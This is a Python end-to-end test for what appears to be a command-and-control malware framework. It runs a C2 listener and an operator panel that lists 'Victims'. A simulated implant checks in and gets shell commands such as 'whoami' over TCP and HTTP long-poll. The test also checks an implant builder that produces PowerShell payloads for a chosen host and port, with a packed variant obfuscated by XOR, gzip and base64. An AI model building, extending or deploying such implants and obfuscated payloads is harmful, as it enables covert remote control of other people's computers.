#!/usr/bin/env python3
"""End-to-end smoke test: fake implant -> C2 listener -> REST API -> result."""
import base64
import gzip
import json
import os
import re
import socket
import sys
import threading
import time
import urllib.error
import urllib.request

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(BASE, "c2"))
os.environ["PANEL_TOKEN"] = "test-token"
os.environ["C2_PORT"] = "18443"
os.environ["PORT"] = "18080"

import server  # noqa: E402

C2_PORT = int(os.environ["C2_PORT"])
HTTP_PORT = int(os.environ["PORT"])
TOKEN = "test-token"
results = []


def check(name, cond, detail=""):
    results.append((name, bool(cond), detail))
    print(("PASS  " if cond else "FAIL  ") + name + (" :: " + str(detail) if detail and not cond else ""))


def http(path, method="GET", payload=None, token=TOKEN):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request("http://127.0.0.1:%d%s&token=%s" % (HTTP_PORT, path, token) if "?" in path
                                 else "http://127.0.0.1:%d%s?token=%s" % (HTTP_PORT, path, token),
                                 data=data, method=method,
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=6) as r:
            body = r.read().decode("utf-8", "replace")
            try:
                return r.status, json.loads(body)
            except ValueError:
                return r.status, body
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def fake_implant(stop):
    while not stop.is_set():
        try:
            s = socket.create_connection(("127.0.0.1", C2_PORT), timeout=4)
            f = s.makefile("rwb")
            f.write((json.dumps({"channel": "hello", "id": "wta-smoke-1",
                                 "info": {"hostname": "SMOKE-PC", "user": "SMOKE\\op",
                                          "os": "Windows 11", "arch": "AMD64"}}) + "\n").encode())
            f.flush()
            while not stop.is_set():
                line = f.readline()
                if not line:
                    break
                cmd = json.loads(line.decode())
                if cmd.get("channel") == "command":
                    out = {"channel": "result", "id": cmd["id"], "ok": True,
                           "data": "echo:" + cmd.get("arg", ""), "binary": False}
                    f.write((json.dumps(out) + "\n").encode())
                    f.flush()
        except Exception:
            pass
        finally:
            try:
                s.close()
            except Exception:
                pass
        time.sleep(0.3)


def main():
    listener = server.ImplantServer(("127.0.0.1", C2_PORT), server.ImplantHandler)
    threading.Thread(target=listener.serve_forever, daemon=True).start()
    panel = server.ThreadingHTTPServer(("127.0.0.1", HTTP_PORT), server.PanelHandler)
    threading.Thread(target=panel.serve_forever, daemon=True).start()
    stop = threading.Event()
    threading.Thread(target=fake_implant, args=(stop,), daemon=True).start()

    time.sleep(0.8)
    st, body = http("/api/health")
    check("health 200", st == 200 and body.get("ok"), body)
    check("health auth flag", body.get("auth") is True)

    st, body = http("/api/sessions")
    check("sessions endpoint", st == 200 and "sessions" in body, body)

    deadline = time.time() + 8
    online = False
    while time.time() < deadline:
        _, s = http("/api/sessions")
        online = any(x["id"] == "wta-smoke-1" and x["status"] == "online" for x in s.get("sessions", []))
        if online:
            break
        time.sleep(0.2)
    check("implant checked in", online)

    st, r = http("/api/session/wta-smoke-1/command", "POST", {"type": "shell", "arg": "whoami"})
    check("command queued", st == 200 and r.get("id"), r)
    cid = r.get("id")

    deadline = time.time() + 8
    got = None
    while time.time() < deadline:
        _, got = http("/api/session/wta-smoke-1/result/" + cid)
        if got and "data" in got:
            break
        time.sleep(0.15)
    check("result returned", bool(got and got.get("data", "").startswith("echo:whoami")), got)

    st, d = http("/api/session/wta-smoke-1")
    check("session detail", st == 200 and d.get("info", {}).get("hostname") == "SMOKE-PC", d)

    st, txt = http("/api/implant?host=1.2.3.4&port=9443")
    check("implant builder", st == 200 and '$Server = "1.2.3.4"' in txt and "$Port = 9443" in txt)

    st, packed = http("/api/implant?host=1.2.3.4&port=9443&pack=1")
    check("packed implant builder", st == 200 and '$d = "' in packed and '$env:WTA' in packed)
    m = re.search(r'\$d = "([^"]+)"', packed) if isinstance(packed, str) else None
    if m:
        obf = base64.b64decode(m.group(1))
        raw = bytes(b ^ server.PACK_KEY[i % len(server.PACK_KEY)] for i, b in enumerate(obf))
        decoded = gzip.decompress(raw).decode("utf-8", "replace")
        check("packed payload roundtrip", '$Server = "1.2.3.4"' in decoded and "$Port = 9443" in decoded)

    st, r = http("/api/session/wta-smoke-1/command", "POST", {"type": "list", "arg": "."})
    check("new command types accepted", st == 200 and bool(r.get("id")))

    st, r = http("/c2/hello", "POST", {"id": "wta-http-1", "info": {"hostname": "HTTP-PC"}})
    check("http transport checkin", st == 200 and r.get("id") == "wta-http-1")
    st, r = http("/api/session/wta-http-1/command", "POST", {"type": "shell", "arg": "id"})
    cid = r.get("id")
    st, r = http("/c2/poll?id=wta-http-1")
    check("http long-poll delivers command", st == 200 and any(c.get("id") == cid for c in r.get("commands", [])))
    st, r = http("/c2/result", "POST", {"session": "wta-http-1", "id": cid, "ok": True, "data": "http-result"})
    check("http result accepted", st == 200 and r.get("ok") is True)
    st, r = http("/api/session/wta-http-1/result/" + cid)
    check("http result visible to panel", st == 200 and r.get("data") == "http-result")

    st, txt = http("/api/implant?host=1.2.3.4&port=443&transport=http")
    check("http transport baked into implant", st == 200 and 'Transport = "Http"' in txt)

    st, stats = http("/api/stats")
    check("stats endpoint", st == 200 and stats.get("total", 0) >= 2 and "version" in stats)

    st, meta = http("/api/session/wta-smoke-1/meta", "POST", {"tags": ["lab", "win11"], "note": "smoke"})
    check("session meta saved", st == 200 and meta.get("tags") == ["lab", "win11"] and meta.get("note") == "smoke")

    st, hist = http("/api/session/wta-smoke-1/history?limit=5")
    check("history pagination", st == 200 and isinstance(hist.get("history"), list) and hist.get("total", 0) > 0)

    st, page = http("/")
    check("panel html served", st == 200 and "Field Console" in page and "Victims" in page)

    st, page = http("/app.js")
    check("panel js served", st == 200 and "builderUrl" in page and "renderVictims" in page)

    st, _ = http("/api/sessions", token="wrong")
    check("auth enforced", st == 401, st)

    stop.set()
    listener.shutdown()
    panel.shutdown()

    bad = [n for n, ok, _ in results if not ok]
    print("\n%d/%d checks passed" % (len(results) - len(bad), len(results)))
    return 1 if bad else 0


if __name__ == "__main__":
    sys.exit(main())
